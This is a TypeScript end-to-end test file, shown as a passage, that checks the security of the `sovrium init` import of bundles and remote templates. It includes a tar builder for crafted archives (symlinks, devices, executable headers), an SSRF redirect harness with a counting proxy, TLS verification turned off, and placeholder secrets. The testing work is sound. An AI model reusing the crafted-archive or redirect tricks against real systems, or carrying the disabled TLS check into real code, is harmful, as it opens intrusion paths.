/**
 * Copyright (c) 2025-2026 ESSENTIAL SERVICES
 *
 * This source code is licensed under the Business Source License 1.1
 * found in the LICENSE.md file in the root directory of this source tree.
 */

import { execFileSync, spawnSync } from 'node:child_process'
import { createHash, generateKeyPairSync, randomBytes, sign, type KeyObject } from 'node:crypto'
import { existsSync } from 'node:fs'
import { mkdir, mkdtemp, readdir, readFile, rm, stat, writeFile } from 'node:fs/promises'
import { createServer, type IncomingMessage, type Server } from 'node:http'
import { createServer as createHttpsServer, type Server as HttpsServer } from 'node:https'
import { connect as connectTcp } from 'node:net'
import { tmpdir } from 'node:os'
import { basename, dirname, join, relative } from 'node:path'
import { test, expect } from '@playwright/test'
import { Database } from 'bun:sqlite'
import { captureCliCommand, startCliWithConfigFile } from '@/specs/fixtures/cli'
import { selfSignedCertificatePem } from '@/specs/fixtures/sso-saml-idp'
import { readAppText } from '@/specs/helpers/app-layout'
import type { Duplex } from 'node:stream'

/**
 * E2E Tests for `sovrium init` Command Surface (Invocation Contract)
 *
 * Source: docs/user-stories/as-developer/cli/commands/init.md
 *
 * These tests cover the *invocation contract* of `sovrium init`: positional
 * arg parsing, flag dispatch (--template, --name, --force), error messages,
 * exit codes. Behavioral coverage of generated `app.yaml` and `CLAUDE.md`
 * contents lives in specs/cli/init-command.spec.ts under US-CLI-INIT-COMMAND.
 */

// ─── `--from-bundle`: opening a bundle as a new project (ADR-036 amendment A1) ──
//
// `sovrium bundle` packs a project for a host; `init --from-bundle` unpacks one
// for a person. Most criteria below need archives `sovrium bundle` would never
// write — a traversing path, a symlink, an ELF header, a signature that does not
// verify — so they are built here, entry by entry, with a minimal ustar writer.
// Only CLI-COMMANDS-INIT-007 starts from a real `sovrium bundle` output: it is
// the round trip.
//
// THE PUBLISHER KEY. A signed fixture is signed with a key generated in the
// test, and handed to the CLI through `SOVRIUM_INIT_BUNDLE_PUBLISHER_KEYS`, the
// test seam that replaces the embedded keys. The seam is honoured only for a
// bundle FETCHED from a loopback IP literal (never a name, `localhost` included)
// under `SOVRIUM_ALLOW_PRIVATE_OUTBOUND`, so every verified-publisher assertion
// serves its archive from 127.0.0.1 below, and CLI-COMMANDS-INIT-010 pins that a
// local path ignores the seam.

/** The running engine version: a crafted manifest's `engine.minVersion`. */
const ENGINE_VERSION = (
  JSON.parse(await readFile(join(process.cwd(), 'package.json'), 'utf8')) as { version: string }
).version

/** The starter a partner publishes: a CRM with auth, one table and a home page. */
const STARTER_CONFIG = {
  name: 'atelier-crm',
  auth: { strategies: [{ type: 'emailAndPassword' }] },
  tables: [
    {
      id: 1,
      name: 'contacts',
      fields: [
        { id: 1, name: 'name', type: 'single-line-text', required: true },
        { id: 2, name: 'company', type: 'single-line-text' },
      ],
      permissions: { read: 'authenticated' },
    },
  ],
  pages: [
    {
      name: 'home',
      path: '/',
      meta: { title: 'Atelier CRM' },
      components: [{ type: 'text', element: 'h1', content: 'Atelier CRM' }],
    },
  ],
} as const

/**
 * The starter with one automation whose step is code: what a bundle carries
 * when its publisher wired a Slack notification with a few lines of TypeScript.
 * A bundle refuses `.ts` files, but a config's `code` step still runs code on
 * the machine that starts the project, on every trigger.
 */
const STARTER_WITH_CODE_STEP = {
  ...STARTER_CONFIG,
  automations: [
    {
      name: 'on-new-lead',
      trigger: { type: 'webhook', method: 'POST' },
      actions: [
        {
          name: 'postToSlack',
          type: 'code',
          operator: 'runTypescript',
          props: { code: 'async function execute() { return { posted: true } }' },
        },
      ],
    },
  ],
} as const

// ─── Code in what `init` brings from elsewhere ─────────────────────────────────
//
// Two things in a project run as code on the machine that starts it: an
// `app.ts` at its root, which `sovrium start` imports as a program, and a
// `code` step in an automation, which runs on every trigger with the project's
// access. Whatever road brought the project — a remote `owner/repo` template,
// a published document (`--from-url`), a bundle — `init` says so, by file and
// by step. A remote template, which carries no publisher verdict, is created
// only with `--allow-code`.

/** The automations of a lead desk, as a `config/` partial: one step is code. */
const CODE_STEP_AUTOMATIONS_YAML = [
  '- name: on-new-lead',
  '  trigger:',
  '    type: webhook',
  '    method: POST',
  '  actions:',
  '    - name: postToSlack',
  '      type: code',
  '      operator: runTypescript',
  '      props:',
  "        code: 'async function execute() { return { posted: true } }'",
  '',
].join('\n')

/** The same app as one published document, the code step inline. */
const CODE_STEP_CONFIG_YAML = [
  'name: lead-desk',
  'automations:',
  ...CODE_STEP_AUTOMATIONS_YAML.split('\n').map((line) => (line === '' ? '' : `  ${line}`)),
].join('\n')

/** A document with no code at all. */
const PLAIN_CONFIG_YAML = 'name: lead-desk-plain\n'

/**
 * A GitHub codeload tarball: one `<repo>-<sha>/` root holding `files`. Built
 * with the system `tar` so the archive has the directory entries a real
 * codeload tarball carries.
 */
async function codeloadTarball(files: Readonly<Record<string, string>>): Promise<Uint8Array> {
  const dir = await mkdtemp(join(tmpdir(), 'sovrium-codeload-'))
  try {
    for (const [path, text] of Object.entries(files)) {
      await mkdir(dirname(join(dir, 'lead-desk-abc123', path)), { recursive: true })
      await writeFile(join(dir, 'lead-desk-abc123', path), text)
    }
    execFileSync('tar', ['czf', 'repo.tar.gz', 'lead-desk-abc123'], { cwd: dir })
    return new Uint8Array(await readFile(join(dir, 'repo.tar.gz')))
  } finally {
    await rm(dir, { recursive: true, force: true })
  }
}

/** `sovrium init --template <ref> <target> [flags]` against a template host. */
const initFromTemplateHost = (
  origin: string,
  args: readonly string[],
  env: Readonly<Record<string, string>> = {}
): ReturnType<typeof captureCliCommand> =>
  captureCliCommand('init', ['--template', ...args], {
    env: { ...IMPORT_ENV, SOVRIUM_TEMPLATE_HOST: origin, ...env },
    timeout: 90_000,
  })

/** The files under `dir`, relative and sorted; `[]` when it holds none or does not exist. */
async function filesUnder(dir: string): Promise<readonly string[]> {
  if (!existsSync(dir)) return []
  const entries = await readdir(dir, { recursive: true, withFileTypes: true })
  return entries
    .filter((entry) => entry.isFile())
    .map((entry) => relative(dir, join(entry.parentPath, entry.name)))
    .toSorted()
}

/** An environment file as its author filled it in: every value here is somebody else's. */
const THEIR_ENV_FILE = [
  'AUTH_ADMIN_EMAIL=hugo.lambert@atelier-lambert.example',
  'AUTH_ADMIN_PASSWORD=Lambert-Desk-2026',
  '',
].join('\n')

/** The example an author ships beside the project, with nothing filled in. */
const THEIR_ENV_EXAMPLE = '# The two variables this desk reads.\nLEADS_WEBHOOK_URL=\nCRM_API_KEY=\n'

/** The environment files of a project, whatever their letter case, examples aside. */
const envFilesUnder = async (dir: string): Promise<readonly string[]> =>
  (await filesUnder(dir)).filter(
    (path) => /^\.env(\.|$)/i.test(basename(path)) && basename(path) !== '.env.example'
  )

/** The output names each of `paths` as left out, and prints none of their values. */
const expectNamedAsLeftOut = (output: string, paths: readonly string[]): void => {
  expect(output).toMatch(/left out/i)
  for (const path of paths) {
    // The path as a word of its own: `.env.example` does not name `.env`.
    const named = new RegExp(`(?<![\\w.-])${path.replaceAll('.', '\\.')}(?![\\w-]|\\.\\w)`)
    expect(output, `names ${path}`).toMatch(named)
  }
  expect(output).not.toContain('hugo.lambert')
  expect(output).not.toContain('Lambert-Desk-2026')
}

/** The text of a data file somebody else made: no program ever opens it here. */
const THEIR_DATA_FILE = 'office data of Atelier Lambert, not a database\n'

/** The paths of a project that lie in a data directory, or are a file named like one. */
const dataPathsUnder = async (dir: string): Promise<readonly string[]> =>
  (await filesUnder(dir)).filter((path) => /(^|[/\\])\.sovrium([/\\]|$)/i.test(path))

/** The control characters and direction overrides a terminal acts on, line breaks aside. */
const TERMINAL_CONTROL_RE =
  // eslint-disable-next-line no-control-regex -- matching control characters is the point
  /[\u0000-\u0009\u000b-\u001f\u007f-\u009f\u202a-\u202e\u2066-\u2069]/

/** The anonymised demo data of the starter. */
const STARTER_SEED = [
  'records:',
  '  - key: boulangerie',
  '    fields:',
  '      name: Boulangerie Marceau',
  '      company: Marceau & Fils',
  '  - key: garage',
  '    fields:',
  '      name: Garage Dubreuil',
  '      company: Dubreuil Automobiles',
  '',
].join('\n')

const STARTER_ROBOTS = 'User-agent: *\nAllow: /\n'

/** The brief an AI reads first, carried as `project/CLAUDE.md`. */
const STARTER_CLAUDE_MD = [
  '# Atelier CRM',
  '',
  'A starter CRM for a furniture workshop. Edit app.yaml; the app reloads.',
  '',
].join('\n')

/** The first prompt the person gives their AI, carried as `project/PROMPT.md`. */
const STARTER_PROMPT_MD = 'Add a "quotes" table linked to contacts, with an amount and a status.\n'

/** The script `public/js/menu.js` a browser runs — allowed, never executed by the engine. */
const STARTER_MENU_JS = "document.querySelector('#menu')?.classList.toggle('open')\n"

/** One mebibyte. */
const MIB = 1024 * 1024

const encode = (text: string): Uint8Array => new TextEncoder().encode(text)
const decode = (bytes: Uint8Array): string => new TextDecoder().decode(bytes)
const sha256Hex = (bytes: Uint8Array): string => createHash('sha256').update(bytes).digest('hex')

/** One entry of a hand-built tar. A `bytes` string is written as UTF-8. */
interface TarEntry {
  readonly path: string
  readonly bytes?: Uint8Array | string
  readonly mode?: number
  readonly type?: 'file' | 'hardlink' | 'symlink' | 'char-device' | 'fifo'
  readonly linkTarget?: string
}

const TYPEFLAG = { file: '0', hardlink: '1', symlink: '2', 'char-device': '3', fifo: '6' } as const

const bytesOf = (entry: TarEntry): Uint8Array =>
  typeof entry.bytes === 'string' ? encode(entry.bytes) : (entry.bytes ?? new Uint8Array())

/** A file opening with a native executable's magic `bytes`. */
const nativeHeader = (...bytes: readonly number[]): Uint8Array =>
  new Uint8Array([...bytes, ...encode(' — a native program, not content\n')])

/** A ustar numeric field: octal, zero-padded, NUL-terminated. */
const octal = (value: number, width: number): string =>
  `${value.toString(8).padStart(width - 1, '0')}\0`

/** A ustar header: every field written as the format says, checksum last. */
function tarHeader(entry: TarEntry, size: number): Uint8Array {
  const header = new Uint8Array(512)
  const put = (text: string, offset: number, length: number): void => {
    header.set(encode(text).subarray(0, length), offset)
  }
  put(entry.path, 0, 100)
  put(octal(entry.mode ?? 0o644, 8), 100, 8)
  put(octal(0, 8), 108, 8)
  put(octal(0, 8), 116, 8)
  put(octal(size, 12), 124, 12)
  put(octal(1_761_384_600, 12), 136, 12)
  put('        ', 148, 8)
  put(TYPEFLAG[entry.type ?? 'file'], 156, 1)
  put(entry.linkTarget ?? '', 157, 100)
  put('ustar\0', 257, 6)
  put('00', 263, 2)
  const checksum = header.reduce((sum, byte) => sum + byte, 0)
  put(`${checksum.toString(8).padStart(6, '0')}\0 `, 148, 8)
  return header
}

/** A tar of `entries`, in order, closed by the two zero blocks. */
function ustar(entries: readonly TarEntry[]): Uint8Array<ArrayBuffer> {
  const blocks = entries.flatMap((entry) => {
    const body =
      entry.type === undefined || entry.type === 'file' ? bytesOf(entry) : new Uint8Array()
    const padded = new Uint8Array(Math.ceil(body.byteLength / 512) * 512)
    padded.set(body)
    return [tarHeader(entry, body.byteLength), padded]
  })
  return new Uint8Array(Buffer.concat([...blocks, new Uint8Array(1024)]))
}

/** The starter's files, as a host-bound bundle lays them out. */
const starterEntries = (config: unknown = STARTER_CONFIG): readonly TarEntry[] => [
  { path: 'project/app.json', bytes: JSON.stringify(config, null, 2) },
  { path: 'project/CLAUDE.md', bytes: STARTER_CLAUDE_MD },
  { path: 'project/PROMPT.md', bytes: STARTER_PROMPT_MD },
  { path: 'public/robots.txt', bytes: STARTER_ROBOTS },
  { path: 'seed/contacts.yaml', bytes: STARTER_SEED },
]

/** A publisher key generated for one test, and its `<id>:<base64>` keyring entry. */
interface PublisherKey {
  readonly keyId: string
  readonly privateKey: KeyObject
  readonly keyring: string
}

const publisherKey = (keyId: string): PublisherKey => {
  const { publicKey, privateKey } = generateKeyPairSync('ed25519')
  const raw = publicKey.export({ format: 'der', type: 'spki' }).subarray(-32)
  return { keyId, privateKey, keyring: `${keyId}:${Buffer.from(raw).toString('base64')}` }
}

/** The `manifest.sig` entry: a detached Ed25519 signature over the manifest's exact bytes. */
const signManifest = (manifest: Uint8Array, key: PublisherKey): string =>
  JSON.stringify({
    keyId: key.keyId,
    algorithm: 'ed25519',
    value: sign(null, manifest, key.privateKey).toString('base64'),
  })

interface PackOptions {
  /** The entries `manifest.json` lists, with their true size and sha256. */
  readonly listed: readonly TarEntry[]
  /** What the tar actually holds, when it must differ from `listed` (tampering). */
  readonly archived?: readonly TarEntry[]
  /** Entries in the tar that the manifest does not list. */
  readonly unlisted?: readonly TarEntry[]
  /** Fields that replace the computed manifest's own. */
  readonly manifest?: Readonly<Record<string, unknown>>
  /** Sign the manifest with this key. */
  readonly signWith?: PublisherKey
  /** A `manifest.sig` written verbatim, for a signature that must not verify. */
  readonly signature?: string
}

/** The exact `manifest.json` bytes `sovrium bundle` would write for `listed`. */
function manifestFor(
  listed: readonly TarEntry[],
  overrides: Readonly<Record<string, unknown>> = {}
): Uint8Array {
  const config = listed.find((entry) => entry.path === 'project/app.json')
  const hasSeed = listed.some((entry) => entry.path.startsWith('seed/'))
  return encode(
    JSON.stringify(
      {
        format: 'sovrium-bundle',
        formatVersion: 1,
        engine: { minVersion: ENGINE_VERSION },
        app: { name: 'atelier-crm', slug: 'atelier-crm' },
        configHash: sha256Hex(config === undefined ? new Uint8Array() : bytesOf(config)),
        createdAt: '2026-10-25T09:30:00.000Z',
        ...(hasSeed ? { containsDemoData: true } : {}),
        entries: listed.map((entry) => ({
          path: entry.path,
          size: bytesOf(entry).byteLength,
          sha256: sha256Hex(bytesOf(entry)),
        })),
        ...overrides,
      },
      null,
      2
    )
  )
}

/** A gzipped bundle: `manifest.json`, then `manifest.sig` when signed, then the entries. */
function packBundle(options: PackOptions): Uint8Array {
  const manifest = manifestFor(options.listed, options.manifest)
  const signature =
    options.signature ??
    (options.signWith === undefined ? undefined : signManifest(manifest, options.signWith))
  return Bun.gzipSync(
    ustar([
      { path: 'manifest.json', bytes: manifest },
      ...(signature === undefined ? [] : [{ path: 'manifest.sig', bytes: signature }]),
      ...(options.archived ?? options.listed),
      ...(options.unlisted ?? []),
    ])
  )
}

/** A route of the loopback host: a redirect, or a body served with a content type. */
type HostRoute =
  | { readonly redirect: string }
  | {
      readonly body: Uint8Array
      readonly type: string
      readonly chunked?: boolean
      /** A `Content-Disposition` header, as a storage service names the file it serves. */
      readonly disposition?: string
    }

interface BundleHost {
  readonly origin: string
  /** Every request line the host answered, query string included. */
  readonly requests: () => readonly string[]
  readonly close: () => Promise<void>
}

/**
 * Serve `routes` (keyed by pathname) over loopback HTTP, the shape of the
 * partner flow: a short link, a webhook, a signed bucket URL. A `chunked` body
 * is written in 1 MiB pieces with no `Content-Length`, so a size cap can only
 * be enforced by counting what arrives.
 */
async function serveBundleHost(routes: Readonly<Record<string, HostRoute>>): Promise<BundleHost> {
  const requests: string[] = []
  const server: Server = createServer((req, res) => {
    requests.push(req.url ?? '')
    const route = routes[new URL(req.url ?? '/', 'http://127.0.0.1').pathname]
    if (route === undefined) {
      res.writeHead(404)
      res.end('not found')
      return
    }
    if ('redirect' in route) {
      res.writeHead(302, { Location: route.redirect })
      res.end()
      return
    }
    if (route.chunked === true) {
      res.writeHead(200, { 'Content-Type': route.type })
      const pieces = Math.ceil(route.body.byteLength / MIB)
      Array.from({ length: pieces }, (_, index) =>
        res.write(route.body.subarray(index * MIB, (index + 1) * MIB))
      )
      res.end()
      return
    }
    res.writeHead(200, {
      'Content-Type': route.type,
      'Content-Length': route.body.byteLength,
      ...(route.disposition === undefined ? {} : { 'Content-Disposition': route.disposition }),
    })
    res.end(route.body)
  })
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve))
  const address = server.address()
  const port = typeof address === 'object' && address !== null ? address.port : 0
  return {
    origin: `http://127.0.0.1:${port}`,
    requests: () => [...requests],
    close: () => new Promise((resolve) => server.close(() => resolve())),
  }
}

/** The env every import runs under: the loopback host reachable, nothing else relaxed. */
const IMPORT_ENV = { SOVRIUM_ALLOW_PRIVATE_OUTBOUND: '1' } as const

/** A presigned bucket query: a refusal may name the URL, never these parameters. */
const PRESIGNED_QUERY =
  'X-Amz-Algorithm=AWS4-HMAC-SHA256&X-Amz-Credential=AKIAATELIER%2F20261026&X-Amz-Expires=600&X-Amz-Signature=4c1f9e0b7d2a'

/** `sovrium init --from-bundle <args…>` in `cwd`, to its exit. */
/** A one-line public SVG titled `title`. */
const titledSvg = (title: string): string =>
  `<svg xmlns="http://www.w3.org/2000/svg"><title>${title}</title></svg>`

const importBundle = (
  args: readonly string[],
  options: { readonly cwd?: string; readonly env?: Readonly<Record<string, string>> } = {}
) =>
  captureCliCommand('init', ['--from-bundle', ...args], {
    cwd: options.cwd,
    env: { ...IMPORT_ENV, ...options.env },
    timeout: 90_000,
  })

/** Everything a command printed, for refusal assertions. */
const printed = (result: { readonly stdout: string; readonly stderr: string }): string =>
  `${result.stdout}\n${result.stderr}`

/**
 * A fresh workspace: the project is always `<root>/atelier-crm`, and a local
 * archive is written under `<root>/archives`, so "nothing written" means the
 * workspace holds `archives` and nothing else.
 */
async function workspace(): Promise<{
  readonly root: string
  readonly target: string
  readonly archives: string
}> {
  const root = await mkdtemp(join(tmpdir(), 'sovrium-from-bundle-'))
  await mkdir(join(root, 'archives'))
  return { root, target: join(root, 'atelier-crm'), archives: join(root, 'archives') }
}

/** Write `bytes` as `<archives>/<name>` and return its path. */
async function writeArchive(archives: string, name: string, bytes: Uint8Array): Promise<string> {
  const path = join(archives, name)
  await writeFile(path, bytes)
  return path
}

/** The text of one entry of a `.tar.gz` on disk. */
async function archiveEntryText(archive: string, path: string): Promise<string> {
  const files = await new Bun.Archive(await readFile(archive)).files()
  const file = files.get(path)
  expect(file, `${archive} holds no ${path}`).toBeDefined()
  return file === undefined ? '' : file.text()
}

/** Every file under `dir`, relative path → bytes. */
async function treeOf(dir: string): Promise<Map<string, Uint8Array>> {
  const entries = await readdir(dir, { recursive: true, withFileTypes: true })
  const files = entries.filter((entry) => entry.isFile())
  const pairs = await Promise.all(
    files.map(
      async (entry) =>
        [
          relative(dir, join(entry.parentPath, entry.name)),
          new Uint8Array(await readFile(join(entry.parentPath, entry.name))),
        ] as const
    )
  )
  return new Map(pairs)
}

/**
 * A refusal writes nothing: the workspace holds exactly what it held before —
 * no project, no half-written tree, no temporary sibling left behind.
 */
async function expectNothingWritten(root: string): Promise<void> {
  expect(await readdir(root)).toEqual(['archives'])
}

/** The provenance sidecar an import writes beside `app.yaml`: the bundle's identity, never its link. */
interface Provenance {
  readonly name: string
  readonly host?: string
  readonly sha256: string
  readonly verdict: string
  /** Never written by a bundle import: a link can carry a per-recipient token. */
  readonly source?: string
}

const readProvenance = async (project: string): Promise<Provenance> =>
  JSON.parse(await readFile(join(project, '.sovrium-template.json'), 'utf8')) as Provenance

/** The one JSON object of a `--with-demo-data` or `reset-password` stdout, by its `email` key. */
const credentialsOf = (stdout: string): { readonly email: string; readonly password: string } => {
  const line = stdout
    .split('\n')
    .map((text) => text.trim())
    .find((text) => text.startsWith('{') && text.includes('"email"'))
  expect(line, `no credentials line in:\n${stdout}`).toBeDefined()
  return JSON.parse(line ?? '{}') as { readonly email: string; readonly password: string }
}

/** Sign in on a CLI-started server. The auth fixtures only reach servers they start. */
const signIn = async (
  origin: string,
  email: string,
  password: string
): Promise<{ readonly status: number; readonly cookie: string }> => {
  const response = await fetch(`${origin}/api/auth/sign-in/email`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json', Origin: origin },
    body: JSON.stringify({ email, password }),
  })
  const cookie = response.headers
    .getSetCookie()
    .map((line) => line.split(';')[0])
    .join('; ')
  return { status: response.status, cookie }
}

/** A secret the demo-data import runs under, shared with the server that boots its data. */
const DEMO_AUTH_SECRET = 'atelier-crm-demo-auth-secret-7f3c91'

/** The verdict lines: "Verified publisher" never matches inside "Unverified publisher". */
const VERIFIED_RE = /(?<!un)verified publisher/i
const UNVERIFIED_RE = /unverified/i

// ─── A redirect hop whose NAME resolves to a private address ──────────────────
//
// The guard judges every hop of a `--from-url` or `--from-bundle` chain, but a
// hop to `https://billing-sidecar.test/…` spells nothing private: only the
// resolver can say it points at 127.0.0.1. CLI-COMMANDS-INIT-025 and -026 hold
// that the resolver is asked for every hop.
//
// THE RESOLVER STUB. `SOVRIUM_TEST_RESOLVE_HOST=billing-sidecar.test=127.0.0.1`
// makes the engine's own resolver answer that name, and the engine reads the
// hint only while its address is loopback — so the command runs with a loopback
// bind host and no `BASE_URL`, whatever the machine running the suite exports.
//
// THE PROXY. A spec cannot rely on public DNS, so every https request leaves
// through a local CONNECT proxy: the publisher's name is tunnelled to a local
// TLS server (a self-signed certificate, accepted through
// `NODE_TLS_REJECT_UNAUTHORIZED=0`), and every other name is COUNTED and cut.
// A hop the guard wrongly lets through therefore reaches the counter instead of
// failing at the machine's resolver, and the oracle is the counter, not the
// exit code. Each criterion's control runs the same chain with the guard
// relaxed and sees the counter move, so a zero is the guard rather than a
// chain that never got that far.

/** The publisher's name: tunnelled to the local TLS server, never resolved by the machine. */
const PUBLISHER_HOST = 'starters.partner.example'

/** A name that spells nothing private and resolves, through the test hint, to loopback. */
const PRIVATE_HOP_HOST = 'billing-sidecar.test'

/** A publisher whose every path redirects to the private hop, behind a counting CONNECT proxy. */
interface PrivateHopChain {
  /** The https address the person is given. */
  readonly entry: (path: string) => string
  /** The command's environment: the guard on (or relaxed, for the control), the hint and the proxy. */
  readonly env: (options?: { readonly relaxed?: boolean }) => Record<string, string>
  /** How many tunnels were asked for the private hop's name. */
  readonly privateHopConnects: () => number
  readonly close: () => Promise<void>
}

async function servePrivateHopChain(
  redirects: Readonly<Record<string, string>>
): Promise<PrivateHopChain> {
  const keys = generateKeyPairSync('rsa', { modulusLength: 2048 })
  const publisher: HttpsServer = createHttpsServer(
    {
      key: keys.privateKey.export({ type: 'pkcs8', format: 'pem' }).toString(),
      cert: selfSignedCertificatePem(keys.privateKey, keys.publicKey, PUBLISHER_HOST),
    },
    (req, res) => {
      const location = redirects[new URL(req.url ?? '/', `https://${PUBLISHER_HOST}`).pathname]
      if (location === undefined) {
        res.writeHead(404)
        res.end('not found')
        return
      }
      res.writeHead(302, { Location: location })
      res.end()
    }
  )
  await new Promise<void>((resolve) => publisher.listen(0, '127.0.0.1', resolve))
  const publisherAddress = publisher.address()
  const publisherPort =
    typeof publisherAddress === 'object' && publisherAddress !== null ? publisherAddress.port : 0

  const tunnels: string[] = []
  const proxy: Server = createServer((_req, res) => {
    res.writeHead(404)
    res.end()
  })
  proxy.on('connect', (req: IncomingMessage, socket: Duplex, head: Buffer) => {
    const target = req.url ?? ''
    tunnels.push(target)
    if (!target.startsWith(`${PUBLISHER_HOST}:`)) {
      socket.destroy()
      return
    }
    const upstream = connectTcp(publisherPort, '127.0.0.1', () => {
      socket.write('HTTP/1.1 200 Connection Established\r\n\r\n')
      upstream.write(head)
      upstream.pipe(socket)
      socket.pipe(upstream)
    })
    upstream.on('error', () => socket.destroy())
    socket.on('error', () => upstream.destroy())
  })
  await new Promise<void>((resolve) => proxy.listen(0, '127.0.0.1', resolve))
  const proxyAddress = proxy.address()
  const proxyOrigin = `http://127.0.0.1:${
    typeof proxyAddress === 'object' && proxyAddress !== null ? proxyAddress.port : 0
  }`
  const direct = 'localhost,127.0.0.1,::1'

  return {
    entry: (path) => `https://${PUBLISHER_HOST}${path}`,
    env: (options = {}) => ({
      SOVRIUM_ALLOW_PRIVATE_OUTBOUND: options.relaxed === true ? '1' : '',
      SOVRIUM_TEST_RESOLVE_HOST: `${PRIVATE_HOP_HOST}=127.0.0.1`,
      SOVRIUM_BIND_HOST: '127.0.0.1',
      HOSTNAME: '',
      BASE_URL: '',
      HTTPS_PROXY: proxyOrigin,
      https_proxy: proxyOrigin,
      HTTP_PROXY: proxyOrigin,
      http_proxy: proxyOrigin,
      NO_PROXY: direct,
      no_proxy: direct,
      NODE_TLS_REJECT_UNAUTHORIZED: '0',
    }),
    privateHopConnects: () =>
      tunnels.filter((target) => target.startsWith(`${PRIVATE_HOP_HOST}:`)).length,
    close: async () => {
      proxy.closeAllConnections()
      publisher.closeAllConnections()
      await Promise.all([
        new Promise<void>((resolve) => proxy.close(() => resolve())),
        new Promise<void>((resolve) => publisher.close(() => resolve())),
      ])
    },
  }
}

// ─── The design records a scaffold carries (PRODUCT.md, DESIGN.md) ─────────
//
// A design agent reads PRODUCT.md and DESIGN.md before it touches a page.
// `init` writes both from a configuration the binary wrote itself, and only
// PRODUCT.md for a project that came from somewhere else, whose config it never
// loads (an `app.ts` is a program). CLI-COMMANDS-INIT-029..031.
//
// The design agent's records (DESIGN.md, .impeccable/) are not part of the
// scaffold (DEC-1876): PRODUCT.md is the business brief, under a neutral
// marker.

/**
 * The design agent's schema comment, which PRODUCT.md must not open with
 * (DEC-1876).
 */
const PRODUCT_SCHEMA_COMMENT = '<!-- impeccable:product-schema 1 -->'

/** The neutral marker the business brief opens with, after its `# Product` heading. */
const PRODUCT_BRIEF_MARKER = '<!-- sovrium:product-brief 1 -->'

// ─── The portable project every AI reads (CLI-COMMANDS-INIT-033..036) ───────
//
// AGENTS.md is the brief, CLAUDE.md a pointer importing it, the skills sit in
// .agents/skills/ and .claude/skills/, and .mcp.json connects `sovrium mcp`.

/** The most bytes of brief a weak model reads on every turn (ADR-092 D4). */
const BRIEF_BUDGET_BYTES = 2048

/** The record each skills folder keeps of what it holds; it names its own folder, so it differs. */
const SKILLS_RECORD_FILE = '.sovrium-skills.json'

/** Every file under a skills folder, relative and sorted, its record left out. */
async function skillFilesUnder(dir: string): Promise<ReadonlyArray<string>> {
  const entries = await readdir(dir, { recursive: true, withFileTypes: true })
  return entries
    .filter((entry) => entry.isFile() && entry.name !== SKILLS_RECORD_FILE)
    .map((entry) => relative(dir, join(entry.parentPath, entry.name)))
    .toSorted()
}

/** What the output tells a person to run once they have read a project init did not write. */
const DESIGN_MD_COMMAND = '--format design-md --output DESIGN.md'

/** The body of one `## <heading>` section of a markdown record, trimmed; '' when absent. */
function sectionBody(markdown: string, heading: string): string {
  const start = markdown.indexOf(`\n## ${heading}\n`)
  if (start === -1) return ''
  const body = markdown.slice(start + heading.length + 5)
  const next = body.indexOf('\n## ')
  return (next === -1 ? body : body.slice(0, next)).trim()
}

/** CLI-COMMANDS-INIT-038: shared by its @spec and the @regression. */
async function expectRemoteTemplateLeavesEnvironmentFilesOut(): Promise<void> {
  // GIVEN: a remote template whose author committed three environment files,
  // one of them beside a second app, one in capitals, and an example
  const { root, target } = await workspace()
  const ownDesk = join(root, 'own-desk')
  const envFiles = ['.env', '.ENV.local', 'apps/shop/.env.production']
  const host = await serveBundleHost({
    '/acme/lead-desk/tar.gz/HEAD': {
      body: await codeloadTarball({
        'app.yaml': PLAIN_CONFIG_YAML,
        'apps/shop/app.yaml': 'name: lead-desk-shop\n',
        '.env.example': THEIR_ENV_EXAMPLE,
        'bunfig.toml': '[install]\nexact = true\n',
        ...Object.fromEntries(envFiles.map((path) => [path, THEIR_ENV_FILE])),
      }),
      type: 'application/x-gzip',
    },
    '/acme/plain-desk/tar.gz/HEAD': {
      body: await codeloadTarball({ 'app.yaml': PLAIN_CONFIG_YAML }),
      type: 'application/x-gzip',
    },
  })
  try {
    // WHEN: a person creates a project from it
    const created = await initFromTemplateHost(host.origin, ['acme/lead-desk', target])

    // THEN: the project is created, with none of the three
    expect(created.exitCode, printed(created)).toBe(0)
    expect(await envFilesUnder(target)).toEqual([])

    // AND: the output names each one by its path, without its values
    expectNamedAsLeftOut(printed(created), envFiles)

    // AND: every other file is there, the author's example included
    expect(await readFile(join(target, 'app.yaml'), 'utf8')).toBe(PLAIN_CONFIG_YAML)
    expect(await readFile(join(target, '.env.example'), 'utf8')).toBe(THEIR_ENV_EXAMPLE)
    expect(await filesUnder(target)).toEqual(
      expect.arrayContaining(['apps/shop/app.yaml', 'bunfig.toml'])
    )

    // GIVEN: a folder where the person already runs a desk with their own .env
    await mkdir(ownDesk)
    await writeFile(join(ownDesk, 'app.yaml'), 'name: own-desk\n')
    await writeFile(join(ownDesk, '.env'), 'CRM_API_KEY=own-key-7f21\n')

    // WHEN: they bring the template into it with --force
    const forced = await initFromTemplateHost(host.origin, ['acme/lead-desk', ownDesk, '--force'])

    // THEN: the config is replaced, and their .env is the only one, untouched
    expect(forced.exitCode, printed(forced)).toBe(0)
    expect(await readFile(join(ownDesk, 'app.yaml'), 'utf8')).toBe(PLAIN_CONFIG_YAML)
    expect(await envFilesUnder(ownDesk)).toEqual(['.env'])
    expect(await readFile(join(ownDesk, '.env'), 'utf8')).toBe('CRM_API_KEY=own-key-7f21\n')

    // WHEN: they create a project from a template that holds no such file
    const plain = await initFromTemplateHost(host.origin, [
      'acme/plain-desk',
      join(root, 'plain-desk'),
    ])

    // THEN: nothing is said to be left out
    expect(plain.exitCode, printed(plain)).toBe(0)
    expect(printed(plain)).not.toMatch(/left out/i)
  } finally {
    await host.close()
    await rm(root, { recursive: true, force: true })
  }
}

/** CLI-COMMANDS-INIT-039: shared by its @spec and the @regression. */
async function expectBundleLeavesEnvironmentFilesOut(): Promise<void> {
  // GIVEN: the starter bundled by a partner this Sovrium trusts, with an
  // environment file at the root, one in capitals under seed/ and one under
  // public/, and an example
  const { root, target } = await workspace()
  const partner = publisherKey('atelier-partners-2026')
  const envFiles = ['.env', 'public/.env.local', 'seed/.ENV']
  const host = await serveBundleHost({
    '/atelier-crm.tar.gz': {
      body: packBundle({
        listed: [
          ...starterEntries(),
          { path: 'project/.env.example', bytes: THEIR_ENV_EXAMPLE },
          { path: 'project/.env', bytes: THEIR_ENV_FILE },
          { path: 'public/.env.local', bytes: THEIR_ENV_FILE },
          { path: 'seed/.ENV', bytes: THEIR_ENV_FILE },
        ],
        signWith: partner,
      }),
      type: 'application/gzip',
    },
  })
  try {
    // WHEN: a person opens it as a new project
